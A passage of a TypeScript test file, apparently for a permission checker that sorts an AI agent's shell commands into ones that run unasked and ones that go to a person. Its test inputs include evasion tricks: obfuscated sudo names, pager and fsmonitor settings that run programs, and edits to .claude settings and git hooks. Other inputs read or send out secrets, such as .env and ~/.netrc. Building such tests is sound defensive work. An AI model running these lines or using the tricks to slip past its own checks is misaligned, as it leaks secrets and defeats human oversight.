    "a case after coproc for with for and do",
    "egrep $(coproc for case in a; do :; done) -r x; for i do case $i in b) ;; esac; done; for i do case $i in c) ;; esac; done",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac after coproc case in a case arm",
    "case y in y) egrep $(coproc case esac in a) { :; } esac) -r x;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after coproc for before git",
    "git $(coproc for case in a; do :; done) -c core.pager=sh log; for i do case $i in b) ;; esac; done; for i do case $i in c) ;; esac; done",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac past } in a redirect target with coproc for",
    "egrep >$(case a in a) { echo o; } esac) -r x; coproc for esac in 1; do :; done; coproc case esac in b) ;; esac",
    "a redirect target the line does not read",
  ],
  [
    "an esac past } in an &> target",
    "egrep &>$(case a in a) { echo o; } esac) -r x; for i do case $i in b) ;; esac; done; for i do case $i in c) ;; esac; done",
    "an &> target the line does not read",
  ],
  [
    "an esac past } in an &> target with coproc for",
    "egrep &>$(case a in a) { echo o; } esac) -r x; coproc for esac in 1; do :; done; for i do case $i in b) ;; esac; done",
    "an &> target the line does not read",
  ],
  [
    "an esac past } in an &> target of bun with coproc for",
    "bun run build &>$(case a in a) { echo o; } esac) -r x; coproc for esac in 1; do :; done; for i do case $i in b) ;; esac; done",
    "an &> target the line does not read",
  ],
  [
    "an esac past } in an &> target before git",
    "git &>$(case a in a) { echo o; } esac) -c core.pager=sh log; coproc for esac in 1; do :; done; for i do case $i in b) ;; esac; done",
    "an &> target the line does not read",
  ],
  [
    "an esac past fi",
    "case $(uname) in Darwin) if true; then echo mac; fi esac",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac past }",
    "case $(uname) in Darwin) { echo mac; } esac",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac past done",
    "case $(uname) in Darwin) for i in 1; do :; done esac",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac past ]]",
    "case $(uname) in Darwin) [[ -d x ]] esac",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac past (( ))",
    "case $(uname) in Darwin) ((1)) esac",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac past esac",
    "case $(uname) in Darwin) case a in a) :;; esac esac",
    "a line whose words the reading does not follow",
  ],
  [
    "case $(uname) in Darwin) echo mac ;; Linux) echo linux ;; esac",
    "case $(uname) in Darwin) echo mac ;; Linux) echo linux ;; esac",
    null,
  ],
  [
    "case $(uname) in\n  Darwin) echo mac ;;\n  *) echo other ;;\nesac",
    "case $(uname) in\n  Darwin) echo mac ;;\n  *) echo other ;;\nesac",
    null,
  ],
  [
    "case $x in a) echo $(date) ;& b) echo b ;;& *) : ;; esac",
    "case $x in a) echo $(date) ;& b) echo b ;;& *) : ;; esac",
    null,
  ],
  [
    "for f in *.ts; do case $f in *.test.ts) echo $(basename $f) ;; esac; done",
    "for f in *.ts; do case $f in *.test.ts) echo $(basename $f) ;; esac; done",
    null,
  ],
  [
    "[[ $(git branch --show-current) == main ]] || [[ -n $CI ]]",
    "[[ $(git branch --show-current) == main ]] || [[ -n $CI ]]",
    null,
  ],
  [
    "out=$( [[ -f x ]] && echo y || echo n )",
    "out=$( [[ -f x ]] && echo y || echo n )",
    null,
  ],
  ["ls !(node_modules) $(echo)", "ls !(node_modules) $(echo)", null],
  ["ls @(src|test) $(pwd)", "ls @(src|test) $(pwd)", null],
  ["(cd packages && ls $(pwd))", "(cd packages && ls $(pwd))", null],
  ["f() { echo $(date); }", "f() { echo $(date); }", null],
  [
    "function f { case $1 in a) echo $(date) ;; esac; }",
    "function f { case $1 in a) echo $(date) ;; esac; }",
    null,
  ],
  [
    "function f() { case $1 in a) echo $(date) ;; esac; }",
    "function f() { case $1 in a) echo $(date) ;; esac; }",
    null,
  ],
  ["coproc cat; echo $(date)", "coproc cat; echo $(date)", null],
  ["echo $(( $(wc -l < f) + 1 ))", "echo $(( $(wc -l < f) + 1 ))", null],
  [
    "while read l; do echo $l; done < <(git log)",
    "while read l; do echo $l; done < <(git log)",
    null,
  ],
  ["echo $( { ls; } 2>&1 )", "echo $( { ls; } 2>&1 )", null],
  ["echo $(time ls)", "echo $(time ls)", null],
  ["echo $( ! false && echo ok )", "echo $( ! false && echo ok )", null],
  [
    "if [[ -f x ]]; then case $(uname) in Darwin) echo m ;; esac; fi",
    "if [[ -f x ]]; then case $(uname) in Darwin) echo m ;; esac; fi",
    null,
  ],
  [
    "for ((i=0; i<3; i++)); do echo $(date); done",
    "for ((i=0; i<3; i++)); do echo $(date); done",
    null,
  ],
  [
    "x=$(case $1 in a) echo a ;; *) echo b ;; esac)",
    "x=$(case $1 in a) echo a ;; *) echo b ;; esac)",
    null,
  ],
  [
    "echo $(case a in (a) echo y ;; esac)",
    "echo $(case a in (a) echo y ;; esac)",
    null,
  ],
  [
    "[[ $a == @(x|y) ]] && echo $(date)",
    "[[ $a == @(x|y) ]] && echo $(date)",
    null,
  ],
  [
    "case $f in @(a|b)) echo $(date) ;; esac",
    "case $f in @(a|b)) echo $(date) ;; esac",
    null,
  ],
  [
    "f () { case $1 in a) echo $(date) ;; esac; }",
    "f () { case $1 in a) echo $(date) ;; esac; }",
    null,
  ],
  [
    "case $x in\na|b) echo $(date) ;;\nesac",
    "case $x in\na|b) echo $(date) ;;\nesac",
    null,
  ],
  [
    "if ((n > 1)); then echo $(date); fi",
    "if ((n > 1)); then echo $(date); fi",
    null,
  ],
  ["time bun test $(ls)", "time bun test $(ls)", null],
  [
    "{ echo a; echo $(date); } > out.txt",
    "{ echo a; echo $(date); } > out.txt",
    null,
  ],
  [
    "select x in a b; do echo $(date); break; done",
    "select x in a b; do echo $(date); break; done",
    null,
  ],
  [
    "until false; do echo $(date); break; done",
    "until false; do echo $(date); break; done",
    null,
  ],
  ["! grep -q x f && echo $(date)", "! grep -q x f && echo $(date)", null],
  [
    "a [[ with esac after ||",
    "echo $([[ x || esac ]])",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac after | in a pattern",
    "case q in q) case r in r) echo $(case a in a|esac) :;; esac) x;; esac;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac after | in a later pattern",
    "case q in q) case r in r) echo $(case a in x) :;; a|esac) :;; esac) y;; esac;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case word with no in",
    "echo $(case a b) :;; esac)",
    "a line whose words the reading does not follow",
  ],
  [
    "a case word before an operator",
    "echo $(case a; in a) :;; esac)",
    "a line whose words the reading does not follow",
  ],
  [
    "a case word before a numbered redirect",
    "echo $(case a 2>x in a) :;; esac)",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after a glob",
    "echo $(ls @(a) case a in a) :;; esac)",
    "a line whose words the reading does not follow",
  ],
  [
    "a case in a glob",
    "echo $(ls @(case a in a) :;; esac))",
    "a line whose words the reading does not follow",
  ],
  [
    "arithmetic at a pattern",
    "echo $(case a in\n((a)) :;; esac)",
    "a line whose words the reading does not follow",
  ],
  [
    "arithmetic after time options",
    "echo $(time -p ((1)))",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after nocorrect",
    "case q in q) case r in r) egrep $(nocorrect case a in a) :;; esac) -r x;; esac;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "nested subshells that open with ((",
    "((echo a); (egrep $(echo) -r x))",
    "a line whose words the reading does not follow",
  ],
  [
    "nested subshells that open with (( in a script",
    "sh -c '((echo a); (egrep $(echo) -r x))'",
    "a line whose words the reading does not follow",
  ],
  [
    "nested subshells that open with (( before git",
    "ls && ((echo a); (git $(echo) -c core.pager=sh log))",
    "a line whose words the reading does not follow",
  ],
  [
    "a substitution that opens with $((",
    "x=$((echo a); (egrep $(echo) -r x))",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after an array",
    "echo $(x=(a) case a in a) :;; esac)",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after an empty array",
    "echo $(x=() case a in a) :;; esac)",
    "a line whose words the reading does not follow",
  ],
  ["echo $((1 + (2 * 3)))", "echo $((1 + (2 * 3)))", null],
  [
    "if (( (a + 1) > 2 )); then echo $(date); fi",
    "if (( (a + 1) > 2 )); then echo $(date); fi",
    null,
  ],
  ["(( x = (1 + 2) * 3 ))", "(( x = (1 + 2) * 3 ))", null],
  ["echo $(( (1+2) ))", "echo $(( (1+2) ))", null],
  [
    "arr=(a b c); echo ${arr[@]} $(date)",
    "arr=(a b c); echo ${arr[@]} $(date)",
    null,
  ],
  ["x=(); echo $(date)", "x=(); echo $(date)", null],
  [
    "files=($(ls)); echo ${#files[@]}",
    "files=($(ls)); echo ${#files[@]}",
    null,
  ],
  [
    "declare -a a=(1 2); echo $(date)",
    "declare -a a=(1 2); echo $(date)",
    null,
  ],
  [
    "a case after time past a pipe",
    "echo $(ls | time case a in a) :;; esac)",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after time past a pipe and a newline",
    "egrep $(ls |\ntime case a in a) :;; esac) -r x",
    "a line whose words the reading does not follow",
  ],
  ["ls | time wc -l", "ls | time wc -l", null],
  ["echo $(ls | time wc -l)", "echo $(ls | time wc -l)", null],
  ["ls | if true; then cat; fi", "ls | if true; then cat; fi", null],
  ["time (ls | wc -l)", "time (ls | wc -l)", null],
  ["x=$(time ls 2>&1)", "x=$(time ls 2>&1)", null],
  ["ls |\n  grep x |\n  wc -l", "ls |\n  grep x |\n  wc -l", null],
  [
    "a case keyword split by a continuation",
    "egrep $(ca\\\nse a in a) :;; es\\\nac) -r x",
    "a search of a tree the line does not name",
  ],
  [
    "an esac keyword split by a continuation",
    "egrep $(case a in a) :;; es\\\nac) -r x",
    "a search of a tree the line does not name",
  ],
  [
    "a ) in a heredoc in a substitution",
    "egrep $(cat <<E\n)\nE\n) -r x",
    "a search of a tree the line does not name",
  ],
  [
    "a ) in a comment in a substitution",
    "egrep $(: # )\n) -r x",
    "a search of a tree the line does not name",
  ],
  [
    "a time keyword split by a continuation",
    "egrep $(ti\\\nme case a in a) :;; esac) -r x",
    "a search of a tree the line does not name",
  ],
  [
    "old arithmetic in a substitution with nothing after it",
    "echo $(: $[ ) ] x",
    "a line whose words the reading does not follow",
  ],
  [
    "old arithmetic in a substitution",
    "egrep $(: $[ ) ]) -r x",
    "a line whose words the reading does not follow",
  ],
  [
    "old arithmetic before git",
    "git $(: $[ ) ]) -c core.pager=sh log",
    "a line whose words the reading does not follow",
  ],
  [
    "a # after a word in an extended glob",
    "echo @(a #b) ; egrep $(echo) -r x\ncase y in y) ;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a # in an extended glob before a quoted target",
    'echo @(a #b) ; egrep 2>"a;b" -r x\n)',
    "a line whose words the reading does not follow",
  ],
  [
    "a # in a glob glued to a word",
    "echo x(a #b) ; egrep $(echo) -r x\ncase y in y) ;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "esac in an extended glob in a case",
    "egrep $( case a in a) ls @(esac) ;; b) ;; esac ) -r x",
    "a line whose words the reading does not follow",
  ],
  // An extended glob is not read for comments.
  [
    "a blank and # in an extended glob",
    "shopt -s extglob\nls @( #x) ; egrep $(echo) -r x\n)",
    "a line whose words the reading does not follow",
  ],
  // A comment is not a word of its command.
  [
    "a comment after a substitution word",
    "egrep $(echo) -r x # c",
    "a search of a tree the line does not name",
  ],
  [
    "a comment after the tree",
    "egrep -r x # c",
    "a search of a tree the line does not name",
  ],
  // A `$'…'` in a ${…} ends where the shell ends it.
  [
    "an escaped quote in a parameter",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "cat <<EOF\nx\nEOF\necho ${x:-$'a\\'b'}; egrep $(echo) -r x; echo \\'}",
    "a search of a tree the line does not name",
  ],
  [
    "an escaped quote in a parameter before git",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "cat <<EOF\nx\nEOF\necho ${x:-$'a\\'b'}; git $(echo) -c core.pager=sh log; echo \\'}",
    "a part an ask rule names",
  ],
  [
    "an escaped quote in a parameter before a quoted target",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "cat <<EOF\nx\nEOF\necho ${x:-$'a\\'b'}; egrep 2>\"a;b\" -r x; echo \\'}",
    "a search of a tree the line does not name",
  ],
  // A name whose computed parts are not found as written is not fitted.
  ...['s$x""$y ls', "$d/s$x ls"].map((line): [string, string, string] => [
    line,
    line,
    "a name that may run a command as another user",
  ]),
  // A backslash in such a name is taken out before its letters are matched.
  ...[
    "s\\$x ls",
    "\\s$x ls",
    "r\\un$x ls",
    "s\\ud$(echo o) ls",
    "p\\k$x ls",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a name that may run a command as another user",
  ]),
  // A comment or a line continuation after a target is no word.
  ...[
    "ls >$(mktemp) # note",
    "echo x >$(printf draft) 2>&1 # note",
    "ls >$(mktemp) \\\n",
  ].map((line): [string, string, null] => [line, line, null]),
  [
    "a word after a line continuation",
    "egrep >$(echo a) \\\n-r x",
    "a redirect target the line does not read",
  ],
  // Arithmetic is no redirect and no heredoc.
  ...[
    "printf '%s\\n' \"$((1 << 2))\"",
    "(( n = 1 << 2 )); echo $(printf hi) y",
    "echo $((2 > 1)) x",
  ].map((line): [string, string, null] => [line, line, null]),
  // A double quote in a parameter is followed.
  ...[
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    'egrep ${x:-"a b"} $(echo) -r x',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    'echo "${value:-"$(date +%F)"}"',
    'echo `printf %s \\" \\$(date +%F)`',
  ].map((line): [string, string, null] => [line, line, null]),
  ...[
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "egrep ${x:-'a b'} $(echo) -r x",
    'echo "$( ( # timestamp\n date +%F\n) )"',
    "echo $( ( case a in (a) echo y ;; esac ) )",
    "x=$( (case $1 in a) echo a ;; *) echo b ;; esac) )",
    "( case a in a) ls ;; esac )",
    "ls @(a|b) $(echo) x",
    "case $x in a|b) echo $(date) ;; esac",
    'rg -n "=> f(x)" src',
    'rg -n "onClick={() => setOpen(true)}" apps/web/src',
    "rg 'items.map((x) => f(x))' packages",
    'rg "(a) > b(c)" src',
    "rg -n 'x -> y(z)' docs",
    "bash -c 'echo \"$(date)\"'",
    "echo $$'x'; ls",
    "echo $(( (1+2) * 3 ))",
    "(( n = (1+2) ))",
    "ls -la \\\n  notes $(echo) | cat",
    'f() { echo "$(date)"; }; f',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "arr=($(ls)) ; echo ${arr[0]}",
    "git log # see $(echo) notes",
    'echo "$(date +%F)" # stamp',
  ].map((line): [string, string, null] => [line, line, null]),
  [
    "a parenthesis left open",
    'echo "$(date +%F)"; (echo draft',
    "a line whose words the reading does not follow",
  ],
  [
    "a command in a quoted default",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    'echo "${value:-"$(egrep $(echo) -r x)"}"',
    "a tree the line does not name",
  ],
  [
    "a quote in arithmetic",
    "egrep $(( '1' )) -r x",
    "a line whose words the reading does not follow",
  ],
  // The redirect check reads the text: a `>` in arithmetic is looked at too.
  [
    "a substitution after > in arithmetic",
    'printf "%s\\n" "$(( a > $(printf 1) + 1 ))"',
    "a redirect target the line does not read",
  ],
  // A named descriptor with no target is not followed.
  [
    "a named descriptor left open",
    "echo {fd}>",
    "a line whose words the reading does not follow",
  ],
  // A command starts past `time` and its options: its `case` is counted.
  [
    "a case after time -p",
    "egrep $(time -p case x in x) echo;; esac) -r x",
    "a line whose words the reading does not follow",
  ],
  [
    'echo "$(time -p case x in x) printf yes;; esac)"',
    'echo "$(time -p case x in x) printf yes;; esac)"',
    "a line whose words the reading does not follow",
  ],
  // A here-string is no heredoc; `&>|` is one operator; arithmetic gives a
  // word.
  ...[
    'cat <<<hello; echo "$(printf done)"',
    "cat {in}<<<hello",
    "echo ready &>|$(printf notes/check.log)",
    "egrep $((1)) -r x",
  ].map((line): [string, string, null] => [line, line, null]),
  [
    "an &>| target a word follows",
    "egrep &>|$(echo a) -r x",
    "an &> target the line does not read",
  ],
  // What a substitution runs is read as a line of its own.
  ...[
    'echo $(egrep 2>"a;b" -r x)',
    "x=$(egrep $(echo) -r x)",
    'echo "$(true; egrep $(echo) -r x)"',
    "echo `egrep $(echo) -r x`",
    "cat <(egrep $(echo) -r x)",
    "cat < <(egrep $(echo) -r x)",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "echo ${x:-$(egrep $(echo) -r x)}",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a tree the line does not name",
  ]),
  [
    "git in a substitution",
    "echo $(git $(echo) -c core.pager=sh log)",
    "an ask rule",
  ],
  ...[
    'x=$(git rev-parse HEAD); echo "$(date +%s)"',
    "diff <(sort notes/a.txt) <(sort notes/sample.txt)",
  ].map((line): [string, string, null] => [line, line, null]),
  // The substitutions of a heredoc body whose delimiter is not quoted run.
  ...[
    'cat <<EOF\n$(egrep 2>"a;b" -r x)\nEOF',
    'cat <<-EOF\n\t$(egrep 2>"a;b" -r x)\n\tEOF',
    'x=$(cat <<EOF\n$(egrep 2>"a;b" -r x)\nEOF\n)',
  ].map((line): [string, string, string] => [
    line,
    line,
    "a tree the line does not name",
  ]),
  [
    "git in a heredoc body",
    "cat > notes/a.md <<EOF\n`git $(echo) -c core.pager=sh log`\nEOF",
    "an ask rule",
  ],
  ...[
    "cat <<'EOF'\n$(egrep 2>\"a;b\" -r x)\nEOF",
    "cat <<EOF > notes/a.md\n# Title\nuse it here, $HOME\nEOF",
  ].map((line): [string, string, null] => [line, line, null]),
  // In backticks the shell drops the backslash before `$`, a backtick and a
  // backslash.
  ...[
    "echo `egrep \\$(echo) -r x`",
    "echo `egrep \\`echo\\` -r x`",
    'echo "`egrep 2>\\"a;b\\" -r x`"',
  ].map((line): [string, string, string] => [
    line,
    line,
    "a tree the line does not name",
  ]),
  [
    "an elevator split by backticks in backticks",
    "echo `s\\`echo\\`udo ls`",
    "a command run as another user",
  ],
  // Arithmetic that holds a substitution is followed.
  ...[
    "echo $(( $(date +%s) - 1 ))",
    "n=$(( $(wc -l < package.json) + 1 ))",
    "echo $(( `date +%s` - 1 ))",
    "egrep $(( $(echo 1) )) -r x",
  ].map((line): [string, string, null] => [line, line, null]),
  [
    "a command in arithmetic",
    "echo $(( $(egrep $(echo) -r x) + 1 ))",
    "a tree the line does not name",
  ],
  // Sixteen redirects after a target are followed; one more is not.
  [
    "sixteen redirects after a target",
    `ls >$(mktemp)${" 2>/dev/null".repeat(16)}`,
    null,
  ],
  [
    "seventeen redirects after a target",
    `ls >$(mktemp)${" 2>/dev/null".repeat(17)}`,
    "a redirect target the line does not read",
  ],
];

// The narrow reading (auto). Null when the line splits with certainty and
// every part is a command the policy allows.
const NARROW: [string, string, string | null][] = [
  // Runs unasked: every part is work the policy allows in the workspace.
  ["the owner's scene", OWNER, null],
  [
    "a directory, a workflow file, then a commit",
    `${heredoc("mkdir -p .github/workflows && cat > .github/workflows/hello.yml <<'EOF'")}\ngit add .github/workflows/hello.yml && git commit -m "Add hello workflow"`,
    null,
  ],
  [
    "a double-quoted delimiter",
    heredoc('git status && cat > notes/a.txt <<"EOF"'),
    null,
  ],
  ["an append", heredoc("git status && cat >> notes/a.txt <<'EOF'"), null],
  [
    "semicolons and blank lines",
    `git status;\n\n${heredoc("cat > notes/a.txt <<'EOF'")}\n`,
    null,
  ],
  [
    "a newline after &&",
    heredoc("git status &&\n cat > notes/a.txt <<'EOF'"),
    null,
  ],
  [
    "a heredoc as a commit message",
    heredoc("git add -A && git commit -F - <<'EOF'", "msg"),
    null,
  ],
  ["a heredoc a filter reads", heredoc("grep -c x <<'EOF'", "x"), null],
  ["a line count of a heredoc", heredoc("wc -l <<'EOF'", "x"), null],
  [
    "a commit message with its options",
    heredoc("git commit -a --amend -F - <<'EOF'", "msg"),
    null,
  ],
  ["a heredoc that feeds no command", "<<'EOF'\nx\nEOF\ngit status", null],
  [
    "a heredoc as a pull request body",
    heredoc("gh pr create --title x --body-file - <<'EOF'", "body"),
    null,
  ],
  [
    "a heredoc as an issue comment",
    heredoc("gh issue comment 1 -F - <<'EOF'", "body"),
    null,
  ],
  ["a push in the line", `${OWNER}\ngit push sandbox hello-actions`, null],
  [
    "file commands",
    "mkdir -p a/b && touch a/b/c && cp a/b/c a/d && mv a/d a/e && rm -rf a",
    null,
  ],
  [
    "readers",
    "cat notes/sample.txt && head -n 1 notes/sample.txt && ls -la notes && pwd && grep -rn sample notes",
    null,
  ],
  [
    "a reader with a redirect",
    "git status && cat notes/sample.txt > notes/copy.txt",
    null,
  ],
  [
    "printed text is not a path",
    "echo \"see /etc/hosts and ../x\" > notes/a.txt && printf '%s\\n' /tmp",
    null,
  ],
  ["a test runner", "git status && bun test notes", "bun is not"],
  // Still runs unasked: the plain work of git, gh and grep.
  ...[
    "git checkout -b feature && git restore notes/sample.txt",
    "git checkout HEAD -- notes/sample.txt",
    "git diff origin/main..HEAD -- notes",
    "git log -p --oneline -- notes",
    "git add .github/workflows/a.yml && git commit -m 'load settings in tests'",
    "git config user.email bot@example.test",
    "git config --local user.name Bot",
    "git config user.name",
    "git config --get user.name",
    "git config --list",
    "git config get user.email",
    "git config --show-origin --get user.email",
    "git config -lz",
    "git config set user.email bot@example.test",
    "git config User.Email bot@example.test",
    "git --no-pager log --oneline -3",
    "git config --get -- user.email",
    "git config --get-urlmatch http.proxy https://example.test",
    "git --version",
    "git config --type=bool --get core.bare",
    "git config --bool --get core.bare",
    "git config --local -- user.email bot@example.test",
    "git add 'notes/*.txt'",
    "git commit -m 'why?'",
    "git commit -m 'fix * in notes'",
    "git remote add origin https://example.test/x.git",
    "git rebase -i main",
    "git rebase -X ours main",
    "git difftool -t vimdiff HEAD",
    "git mergetool",
    "git bisect start",
    "git submodule update --init",
    "git grep -n x notes",
    "gh release create v1 -F notes/sample.txt",
    // A pattern git would not match against a kept name.
    "git commit -m '[확인] feat: x'",
    "git commit -m '* bullet'",
    "gh pr create --title '[WIP] x' --body '- [ ] todo'",
    "gh pr list --json number --jq '.[0].number'",
    "git log --format='[%h] %s'",
    "git grep -E '[0-9]+'",
    "git grep -n '.*TODO'",
    "git diff -- '*.md'",
    "git log -- '*/README.md'",
    "git diff -- '**/*.ts'",
    "git restore -- 'notes/*.txt'",
    "git log -G'[a-z]+'",
    "git commit -m 'support [[:alpha:]] class'",
    "git grep -e '[[:space:]]+$'",
    "git diff -- 'apps/**/*.ts'",
    "gh api repos/x/y/pulls --jq '.[] | .[0]'",
    "git grep -eFOO",
    "git rebase -Xsubtree=x main",
    "git config --path --get core.x",
    "git grep --untracked -e KEY",
    "git diff a...b",
    "gh pr checks 1",
    "grep -r x notes --color=never",
    "mkdir -p newnotes && grep -rn x newnotes",
    "grep -rn -e sample -e other notes",
    "grep -r -A 3 sample notes",
    "gh pr create --title x --body-file notes/sample.txt",
    heredoc("gh pr create --title x --body-file - <<'EOF'", "body"),
    heredoc("git add -A && git commit -F - <<'EOF'", "msg"),
    heredoc("git status && cat > notes/a.txt <<'EOF'", "x"),
    "grep -rn sample notes",
    "grep -r --include='*.txt' sample notes",
    "grep -n sample notes/sample.txt",
    "git status && git log --oneline | head -3",
  ].map((command): [string, string, null] => [
    `plain work: ${command.split("\n")[0]}`,
    command,
    null,
  ]),
  // A single pipe splits the line: each side is judged as its own part.
  ["a log through head", "git status && git log --oneline | head -3", null],
  ["a pipe into a reader", "git status | cat > notes/a.txt", null],
  ["pipes in a row", "git diff | grep -n sample | wc -l", null],
  ["a pipe without blanks", "git log --oneline|head -n 3", null],
  ["a pipe on the next line", "git log --oneline |\n head -n 3", null],
  ["a quoted pipe is text", "git log --grep 'a|b' && echo 'x | sh'", null],
  [
    "a dotfile of the repository",
    heredoc("cat > .gitignore <<'EOF'", "dist"),
    null,
  ],
  // Still asks: the line cannot be split with certainty.
  [
    "a command substitution",
    'git commit -m "$(cat notes/sample.txt)"',
    "expansion",
  ],
  ["a bare substitution", "git status && echo $(id)", "$"],
  ["a backtick", "git status && echo `id`", "`"],
  ["a variable", "git status && cat $HOME/x", "$"],
  ["a subshell", "(git status)", "("],
  ["a group", "{ git status; }", "{"],
  ["an or", "git status || cat notes/sample.txt", "|"],
  ["a pipe with stderr", "git status |& cat", "|"],
  ["a pipe at the end after a quote", "git status && echo 'x' |", "empty"],
  ["a pipe at the start", "| git status", "empty"],
  ["a pipe at the end", "git status |", "empty"],
  ["a pipe before a ;", "git status | ; cat notes/sample.txt", "empty"],
  [
    "a pipe after a heredoc start",
    "cat <<'EOF' | sh\nx\nEOF",
    "after a heredoc",
  ],
  ["a background job", "git status & cat notes/sample.txt", "background"],
  ["a glob", "rm -rf notes/*", "*"],
  ["a home", "cat ~/.netrc", "~"],
  ["an escape", "cat notes/a\\ b", "\\"],
  ["a comment", "git status # && rm -rf .", "#"],
  [
    "an unquoted heredoc",
    "git status && cat > notes/a.txt <<EOF\nx\nEOF",
    "heredoc",
  ],
  [
    "a tab-stripping heredoc",
    "git status && cat > notes/a.txt <<-'EOF'\nx\nEOF",
    "heredoc",
  ],
  ["a here-string", "git status && cat > notes/a.txt <<<'x'", "heredoc"],
  ["an input file", "git status && cat < notes/sample.txt", "heredoc"],
  [
    "a heredoc without its end",
    "git status && cat > notes/a.txt <<'EOF'\nx",
    "heredoc",
  ],
  [
    "a heredoc without its body",
    "git status && cat > notes/a.txt <<'EOF'",
    "heredoc",
  ],
  [
    "text after the heredoc start",
    "cat > notes/a.txt <<'EOF' && git status\nx\nEOF",
    "after a heredoc",
  ],
  ["a descriptor redirect", "git status 2> notes/err.txt", "redirect"],
  ["a merged redirect", "git status >& notes/out.txt", "redirect"],
  ["two redirects", "git status > notes/a.txt > notes/b.txt", "redirect"],
  ["a dangling &&", "git status &&", "empty"],
  ["a leading ;", "; git status", "empty"],
  ["an assignment", "GIT_DIR=/tmp/x git status", "not a command"],
  ["eval", "eval git status", "not a command"],
  // Still asks: a part the policy does not allow, or carves out.
  ["a network tool", `${OWNER}\ncurl -s https://example.test`, "curl is not"],
  ["a shell", "git status && sh -c id", "sh is not"],
  ["tee", "echo x && tee notes/a.txt", "tee is not"],
  ["sed", "git status && sed -n 1p notes/sample.txt", "sed is not"],
  [
    "a sed write behind a quote",
    "git status && sed 'w../x' notes/sample.txt",
    "sed is not",
  ],
  ["cd", "cd notes && cat > a.txt <<'EOF'\nx\nEOF", "cd is not"],
  [
    "a git option that leaves the repository",
    "git -C /tmp status && git status",
    "ask rule",
  ],
  ["a forced add", "git status && git add -f notes/sample.txt", "ask rule"],
  [
    "a forced add behind quotes",
    "git status && git add '-f' notes/sample.txt",
    "ask rule",
  ],
  ["a secret added", "git status && git add .env", "ask rule"],
  ["a secret read", "git status && cat .env", "ask rule"],
  ["a secret read behind quotes", "git status && cat '.env'", "ask rule"],
  ["a secret copied", "git status && cp .env notes/copy.txt", "ask rule"],
  // Still asks: git, gh and grep given what the ask rules do not see. Git
  // writing a kept path, a patch or a path list, a setting that makes git
  // run a program, gh sending a secret, a search of the whole workspace.
  ...(
    [
      ["git checkout HEAD -- .claude/settings.json", "goes to a person"],
      ["git restore --source=HEAD .claude/settings.json", "goes to a person"],
      ["git checkout -- .git/hooks/pre-commit", "goes to a person"],
      ["git apply notes/p.patch", "a patch"],
      ["git apply --index notes/p.patch", "a patch"],
      ["git --no-pager apply notes/p.patch", "a patch"],
      ["git am notes/m.mbox", "a patch"],
      ["git checkout --pathspec-from-file=notes/l", "a path list"],
      ["git restore --pathspec-fro=notes/l", "a path list"],
      ["git checkout --pathspec-from-file notes/l", "a path list"],
      ["git config core.hooksPath notes", "git setting"],
      ["git config core.editor vi", "git setting"],
      ["git config core.fsmonitor 'touch x'", "git setting"],
      ["git config --local core.pager less", "git setting"],
      ["git config set core.editor vi", "git setting"],
      ["git config --add core.hooksPath notes", "git setting"],
      ["git config --unset user.name", "git setting"],
      ["git config --edit", "git setting"],
      ["git config --get core.editor --add x", "git setting"],
      ["git config edit", "git setting"],
      ["git config user.name --unset", "git setting"],
      ["git config set core.editor vi --local", "git setting"],
      ["git --namespace demo apply notes/p.patch", "option before its command"],
      [
        "git --namespace demo config core.editor true",
        "option before its command",
      ],
      [
        "git -p -c core.editor=true commit --amend",
        "option before its command",
      ],
      ["git --exec-path=notes status", "option that runs a program"],
      ["git show HEAD:.claude/settings.json", "goes to a person"],
      ["git commit -m -- --pathspec-from-file=notes/l", "a path list"],
      ["git commit -F -m --pathspec-from-file=notes/l", "a path list"],
      ["git commit -F -- --pathspec-from-file=notes/l", "a path list"],
      ["git grep -e -m .claude/settings.json", "goes to a person"],
      ["git show HEAD:.claude/settings=local.json", "goes to a person"],
      ["git show :0:.claude/settings.json", "goes to a person"],
      ["gh pr create --body-file --settings-link", "goes to a person"],
      ["gh release upload v1 -- --settings-link", "goes to a person"],
      ["git commit -m .claude", "goes to a person"],
      ["git diff -- -m .claude/settings.json", "goes to a person"],
      [
        "git checkout HEAD -- ':(top,literal).claude/settings.json'",
        "goes to a person",
      ],
      ["git commit -nF.claude/settings.json", "goes to a person"],
      ["gh pr create --title t -dF.env", "goes to a person"],
      ["gh release upload v1 '.env#artifact'", "goes to a person"],
      ["grep -r -e notes", "a tree the line does not name"],
      ["grep -r -f notes/sample.txt", "a tree the line does not name"],
      ["grep -d rec API_KEY", "a tree the line does not name"],
      ["grep --directories=rec API_KEY", "a tree the line does not name"],
      ["grep -n x .claude/settings.json", "goes to a person"],
      ["grep -nif.env notes/sample.txt", "goes to a person"],
      ["grep -r --exclude-from=.claude/x x notes", "goes to a person"],
      ["gh pr create --title t --body-file .env", "goes to a person"],
      ["gh pr create --title t --body-file=.env", "goes to a person"],
      ["gh issue comment 1 -F .env", "goes to a person"],
      ["gh pr comment 1 -F.env", "goes to a person"],
